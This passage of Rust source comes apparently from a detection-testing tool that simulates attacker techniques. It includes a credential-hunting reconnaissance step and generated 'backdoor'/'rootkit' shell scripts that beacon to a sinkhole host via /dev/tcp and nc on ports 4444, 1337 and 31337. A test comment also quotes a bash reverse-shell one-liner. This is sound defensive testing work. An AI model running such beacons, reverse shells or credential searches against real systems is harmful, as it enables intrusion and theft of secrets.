    log_message(f"Interesting Open Files: {{len(results['open_files_interesting'])}}")
    log_message(f"Credential Env Vars: {{len(results['environ_credentials'])}}")
    log_message(f"Sensitive Files Found: {{len(results['files_found'])}}")
    log_message(f"Network Connections: {{len(results['network_connections'])}}")
    log_message("")
    log_message("All reconnaissance activities completed successfully")
    log_message(f"Console log: {{LOG_FILE}}")
    log_message(f"Comprehensive report: {{RECON_REPORT}}")

if __name__ == "__main__":
    main()
"#
            );

            if dry_run {
                info!("[DRY RUN] Would execute Python reconnaissance with persistent listener:");
                info!("  - Persistent socket listener with {listener_timeout}s accept() loop on 127.0.0.1:{listener_port}");
                info!("  - /proc/*/fd enumeration for open files across all processes");
                info!("  - Environment variable credential hunting (API_KEY, PASSWORD, TOKEN, SECRET)");
                info!("  - Process enumeration via /proc");
                info!("  - Recursive file search for credentials");
                info!("  - Network connection enumeration");
                info!("  - Comprehensive report to /tmp/signalbench_python_recon_[session_id].txt");

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would execute ENHANCED Python reconnaissance with persistent listener and proc enumeration".to_string(),
                    artifacts: vec![script_file, log_file, recon_report],
                    cleanup_required: false,
                });
            }

            // Create the script file
            run.script(&script_file, &script_content)?;

            // Make the script executable
            let status = Command::new("chmod")
                .args(["+x", &script_file])
                .status()
                .await
                .map_err(|e| format!("Failed to make script executable: {e}"))?;

            if !status.success() {
                return Err("Failed to make script executable".to_string());
            }

            info!("Created Python reconnaissance script: {script_file}");
            info!("Executing Python reconnaissance...");

            // Execute via /bin/sh -c so the process tree is signalbench -> sh
            // -> python3 rather than signalbench -> python3 directly. Real
            // attackers invariably invoke Python through a shell; behavioural
            // rules calibrated on Linux endpoints expect that lineage.
            // -I: python imports nothing from the script's directory.
            let shell_command = format!("python3 -I {script_file}");
            let output = Command::new("/bin/sh")
                .arg("-c")
                .arg(&shell_command)
                .limit(Duration::from_secs(listener_timeout + 90))
                .output()
                .await
                .map_err(|e| format!("Failed to execute reconnaissance script: {e}"))?;

            // Parse output for summary
            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);

            // Extract key metrics from output
            let mut summary_parts: Vec<String> = vec![];

            if let Some(listener_line) = stdout
                .lines()
                .find(|l| l.contains("Socket listener completed"))
            {
                summary_parts.push(
                    listener_line
                        .split(']')
                        .next_back()
                        .unwrap_or("Persistent socket listener")
                        .trim()
                        .to_string(),
                );
            }
            if let Some(fd_line) = stdout
                .lines()
                .find(|l| l.contains("Total open file descriptors"))
            {
                summary_parts.push(
                    fd_line
                        .split(']')
                        .next_back()
                        .unwrap_or("FD enumeration")
                        .trim()
                        .to_string(),
                );
            }
            if let Some(cred_line) = stdout
                .lines()
                .find(|l| l.contains("Credential-related env vars"))
            {
                summary_parts.push(
                    cred_line
                        .split(']')
                        .next_back()
                        .unwrap_or("Credential hunting")
                        .trim()
                        .to_string(),
                );
            }
            if let Some(proc_line) = stdout.lines().find(|l| l.contains("processes enumerated")) {
                summary_parts.push(
                    proc_line
                        .split(']')
                        .next_back()
                        .unwrap_or("Process scan")
                        .trim()
                        .to_string(),
                );
            }
            if stdout.contains("Comprehensive report written") {
                summary_parts.push(format!("Report: {recon_report}"));
            }

            let success_msg = if summary_parts.is_empty() {
                format!("Executed enhanced Python reconnaissance (session: {session_id})")
            } else {
                format!(
                    "Python reconnaissance complete (session: {session_id}): {}",
                    summary_parts.join(", ")
                )
            };

            info!("{success_msg}");
            info!("Console log: {log_file}");
            info!("Comprehensive report: {recon_report}");

            if !stderr.is_empty() {
                warn!("Python script errors: {stderr}");
            }

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: output.status.success(),
                message: success_msg,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}
/// ETXTBSY can still hit an exec briefly if another thread forked while the
/// script's write handle was open (the child holds the fd until its own
/// exec); retry a few times before giving up.
const ETXTBSY_RETRIES: u32 = 5;

/// Run a script `RunFiles::script` made: written, closed and 0700.
async fn exec_script(path: &str) -> std::io::Result<std::process::Output> {
    let mut tries = 0;
    loop {
        match Command::new(path).limit(Duration::from_secs(60)).output().await {
            Err(e) if e.raw_os_error() == Some(libc::ETXTBSY) && tries < ETXTBSY_RETRIES => {
                tries += 1;
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            r => return r,
        }
    }
}

/// Result for T1059.004.001: success only when the scripts actually ran.
fn uncommon_commands_outcome(
    started: usize,
    total: usize,
    last_error: Option<&str>,
) -> (bool, String) {
    if started == 0 {
        (
            false,
            format!(
                "None of the {total} uncommon remote shell commands could be executed: {}",
                last_error.unwrap_or("no command started")
            ),
        )
    } else if started < total {
        (
            true,
            format!(
                "[PARTIAL] Executed {started} of {total} uncommon remote shell commands (last error: {})",
                last_error.unwrap_or("unknown")
            ),
        )
    } else {
        (
            true,
            format!("Successfully executed {total} uncommon remote shell commands"),
        )
    }
}

/// Make one uncommon command in the run's directory.  The same name can be
/// drawn twice: the second has a subdirectory of its own, and the program's
/// name stays as it is.
fn stage_uncommon_command(
    run: &mut RunFiles,
    cmd_dir: &str,
    idx: usize,
    cmd_name: &str,
    script: &str,
) -> Result<String, String> {
    let mut path = format!("{cmd_dir}/{cmd_name}");
    if std::path::Path::new(&path).exists() {
        let dir = run.dir(Some(&format!("{cmd_dir}/{idx}")), cmd_dir)?;
        path = format!("{dir}/{cmd_name}");
    }
    run.script(&path, script)?;
    Ok(path)
}

const UNCOMMON_DEFAULT_LOG: &str = "/tmp/signalbench_uncommon_cmds";

pub struct UncommonRemoteShellCommands {}

#[async_trait]
impl AttackTechnique for UncommonRemoteShellCommands {
    fn info(&self) -> Technique {
        Technique {
            id: "T1059.004.001".to_string(),
            name: "Uncommon Remote Shell Commands".to_string(),
            description: "Generates telemetry for uncommon command execution patterns with suspicious command names: shell scripts named signalbench_backdoor, signalbench_rootkit and the like, made in a private directory under /tmp and run from it".to_string(),
            category: "execution".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "command_count".to_string(),
                    description: "Number of uncommon commands to execute".to_string(),
                    required: false,
                    default: Some("5".to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "File to save command execution log to".to_string(),
                    required: false,
                    default: Some(UNCOMMON_DEFAULT_LOG.to_string()),
                },
            ],
            detection: "Monitor for execution of uncommon binaries with suspicious names indicating potential remote access tools".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        use rand::prelude::IndexedRandom;

        let command_count: usize = config
            .parameters
            .get("command_count")
            .unwrap_or(&"5".to_string())
            .parse()
            .unwrap_or(5);

        let requested_log = param(config, "log_file");

        // Scary-sounding command suffixes for simulation
        let scary_suffixes = vec![
            "backdoor",
            "rootkit",
            "keylogger",
            "cryptominer",
            "ransomware",
            "botnet",
            "exploit",
            "shellcode",
            "payload",
            "dropper",
            "stealer",
            "trojan",
            "beacon",
            "implant",
            "injector",
            "dumper",
            "exfiltrate",
            "scanner",
            "harvester",
            "persistence",
        ];

        // Generate random selections BEFORE async block
        let mut rng = rand::rng();
        let mut command_list = Vec::new();
        for _ in 0..command_count {
            let suffix = scary_suffixes.choose(&mut rng).unwrap_or(&"backdoor");
            command_list.push(format!("signalbench_{suffix}"));
        }

        Box::pin(async move {
            if dry_run {
                info!(
                    "[DRY RUN] Would execute uncommon commands: {}",
                    command_list.join(", ")
                );
                info!("[DRY RUN] Would resolve sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22); on fallback, traffic is unidirectional (send-only)");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!("DRY RUN: Would execute {command_count} uncommon commands; network targets resolve sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22)"),
                    artifacts: vec![requested_log.unwrap_or_else(|| UNCOMMON_DEFAULT_LOG.to_string())],
                    cleanup_required: false,
                });
            }

            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;

            // The scripts are root's to run: in a directory of this run's
            // own, never /tmp/signalbench_backdoor (rc safety S19: made by
            // another user first, that file stayed theirs, and ran as root).
            let mut run = RunFiles::new();
            let cmd_dir = run.dir(None, "/tmp/signalbench_uncommon_commands")?;
            let (_, mut log) = run.log(requested_log.as_deref(), UNCOMMON_DEFAULT_LOG)?;

            writeln!(log, "=== SignalBench Uncommon Remote Shell Commands ===")
                .map_err(|e| format!("Failed to write to log file: {e}"))?;
            writeln!(log, "Time: {}", chrono::Local::now().to_rfc3339())
                .map_err(|e| format!("Failed to write to log file: {e}"))?;
            writeln!(log, "Command count: {command_count}")
                .map_err(|e| format!("Failed to write to log file: {e}"))?;
            writeln!(log).map_err(|e| format!("Failed to write to log file: {e}"))?;

            // Create and execute each uncommon command
            let mut started = 0usize;
            let mut last_error: Option<String> = None;
            for (idx, cmd_name) in command_list.iter().enumerate() {
                writeln!(log, "=== Executing: {cmd_name} ===")
                    .map_err(|e| format!("Failed to write to log file: {e}"))?;

                // Create a shell script with the scary name that attempts suspicious network activity
                // Outbound connections to known bad ports generate network telemetry
                let script_content = format!(
                    r#"#!/bin/sh
echo 'SignalBench telemetry generator - {0} executed'
echo 'Timestamp: {1}'
echo 'User: {2}'
# Outbound connection attempts to known bad ports (generates network telemetry)
echo 'Attempting outbound connections to suspicious ports...'
timeout 2 bash -c 'echo "BEACON" > /dev/tcp/{3}/4444' 2>/dev/null || true
timeout 2 bash -c 'echo "C2" > /dev/tcp/{3}/1337' 2>/dev/null || true
timeout 2 bash -c 'echo "SHELL" > /dev/tcp/{3}/31337' 2>/dev/null || true
timeout 2 nc -zv {3} 4444 2>&1 || true
timeout 2 nc -zv {3} 1337 2>&1 || true
echo 'Network telemetry generation complete'
"#,
                    cmd_name,
                    chrono::Local::now().to_rfc3339(),
                    whoami::username(),
                    sinkhole_ip
                );

                // Write the script and CLOSE it before it is executed: Linux
                // refuses to exec an inode that still has an open writer
                // (ETXTBSY), which made every exec here fail while the
                // technique reported success (val110 IE-1).
                let cmd_path =
                    stage_uncommon_command(&mut run, &cmd_dir, idx, cmd_name, &script_content)?;

                // Make it executable (the chmod exec is part of the telemetry;
                // the file is already 0700)
                let _ = Command::new("chmod").args(["+x", &cmd_path]).status().await;

                // Execute the uncommon command
                info!("Executing uncommon command: {cmd_name}");
                let output = exec_script(&cmd_path).await;
                match output {
                    Ok(output) => {
                        started += 1;
                        writeln!(log, "Exit Code: {}", output.status.code().unwrap_or(-1))
                            .map_err(|e| format!("Failed to write to log file: {e}"))?;
                        writeln!(log, "Output:")
                            .map_err(|e| format!("Failed to write to log file: {e}"))?;
                        log.write_all(&output.stdout)
                            .map_err(|e| format!("Failed to write to log file: {e}"))?;
                        if !output.stderr.is_empty() {
                            writeln!(log, "Stderr:")
                                .map_err(|e| format!("Failed to write to log file: {e}"))?;
                            log.write_all(&output.stderr)
                                .map_err(|e| format!("Failed to write to log file: {e}"))?;
                        }
                    }
                    Err(e) => {
                        warn!("Could not execute {cmd_path}: {e}");
                        last_error = Some(e.to_string());
                        writeln!(log, "Error executing command: {e}")
                            .map_err(|e| format!("Failed to write to log file: {e}"))?;
                    }
                }

                writeln!(log).map_err(|e| format!("Failed to write to log file: {e}"))?;
            }

            info!("Executed {started}/{command_count} uncommon remote shell commands");
            let (success, message) = uncommon_commands_outcome(
                started,
                command_count,
                last_error.as_deref(),
            );

            Ok(SimulationResult {
                technique_id: self.info().id,
                success,
                message,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// val110 IE-1: the script was exec'd while File::create's handle was
    /// still open, so every exec failed with ETXTBSY.  A script the run made
    /// can be executed straight away.
    #[tokio::test]
    async fn a_written_script_executes_at_once() {
        let mut run = RunFiles::new();
        let dir = run.dir(None, "/tmp/signalbench_exec_test").unwrap();
        for i in 0..5 {
            let path = format!("{dir}/signalbench_beacon{i}");
            run.script(&path, "#!/bin/sh\necho ran-$1\n").unwrap();
            let out = exec_script(&path).await.expect("the exec must not hit ETXTBSY");
            assert!(out.status.success());
            assert_eq!(String::from_utf8_lossy(&out.stdout), "ran-\n");
        }
    }

    /// `bash -i >& /dev/tcp/127.0.0.1/4444` as root gives whoever listens
    /// there a root shell: the port is held so nobody can, and one that is
    /// taken is never connected to.
    #[tokio::test]
    async fn the_loopback_reverse_shell_can_reach_nobody() {
        let held = hold_loopback_port(0).unwrap();
        let addr = held.local_addr().unwrap();
        assert!(std::net::TcpListener::bind(addr).is_err(), "another listener took the held port");
        assert!(std::net::TcpListener::bind(("0.0.0.0", addr.port())).is_err());
        let e = tokio::net::TcpStream::connect(addr).await.unwrap_err();
        assert_eq!(e.kind(), std::io::ErrorKind::ConnectionRefused);
        drop(held);
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        assert!(hold_loopback_port(listener.local_addr().unwrap().port()).is_err());
        let any = std::net::TcpListener::bind("0.0.0.0:0").unwrap();
        assert!(hold_loopback_port(any.local_addr().unwrap().port()).is_err());
    }

    /// With a listener on the port the shell technique makes no connection,
    /// and its files are its own and gone after cleanup.
    #[tokio::test]
    async fn the_shell_technique_gives_a_local_listener_nothing() {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let port = listener.local_addr().unwrap().port().to_string();
        let temp = tempfile::tempdir().unwrap();
        let log = temp.path().join("shell.log");
        let mut config = TechniqueConfig::default();
        config.parameters.insert("listener_port".into(), port);
        config.parameters.insert("log_file".into(), log.to_string_lossy().into_owned());
        let t = CommandLineInterface {};
        let r = t.execute(&config, false).await.unwrap();
        assert!(listener.accept().is_err(), "a shell was offered to the listener");
        let text = std::fs::read_to_string(&log).unwrap();
        assert!(text.contains("skipped"), "{text}");
        assert!(text.contains("Suspicious payload executed from /dev/shm"), "{text}");
        t.cleanup(&r.artifacts).await.unwrap();
        for a in &r.artifacts {
            assert!(!std::path::Path::new(a).exists(), "{a} left");
        }
    }

    /// rc safety S19: /tmp/signalbench_<suffix> made by another user first
    /// stayed theirs, and ran as root.
    #[tokio::test]
    async fn uncommon_commands_run_from_a_private_directory() {
        use std::os::unix::fs::PermissionsExt;
        let mut run = RunFiles::new();
        let dir = run.dir(None, "/tmp/signalbench_uncommon_commands").unwrap();
        let mode = |p: &str| std::fs::symlink_metadata(p).unwrap().permissions().mode() & 0o777;
        for idx in 0..3 {
            let script = "#!/bin/sh\necho $0\n";
            let path = stage_uncommon_command(&mut run, &dir, idx, "signalbench_backdoor", script).unwrap();
            assert!(path.starts_with("/tmp/signalbench_uncommon_commands_"), "{path}");
            assert!(path.ends_with("/signalbench_backdoor"), "{path}");
            assert_eq!(mode(&path), 0o700);
            assert_eq!(mode(std::path::Path::new(&path).parent().unwrap().to_str().unwrap()), 0o700);
            let out = exec_script(&path).await.unwrap();
            assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), path);
        }
        // one planted in the directory's place is never used
        let planted = format!("{dir}/signalbench_rootkit");
        std::os::unix::fs::symlink("/bin/true", &planted).unwrap();
        let path = stage_uncommon_command(&mut run, &dir, 9, "signalbench_rootkit", "#!/bin/sh\n").unwrap();
        assert_ne!(path, planted);
    }

    #[test]
    fn success_requires_a_script_that_ran() {
        let (ok, msg) = uncommon_commands_outcome(0, 5, Some("Text file busy (os error 26)"));
        assert!(!ok, "no script started must not be a success: {msg}");
        assert!(msg.contains("Text file busy"));
        let (ok, msg) = uncommon_commands_outcome(3, 5, Some("x"));
        assert!(ok && msg.starts_with("[PARTIAL]"), "{msg}");
        let (ok, msg) = uncommon_commands_outcome(5, 5, None);
        assert!(ok && msg.starts_with("Successfully executed 5"), "{msg}");
    }
}
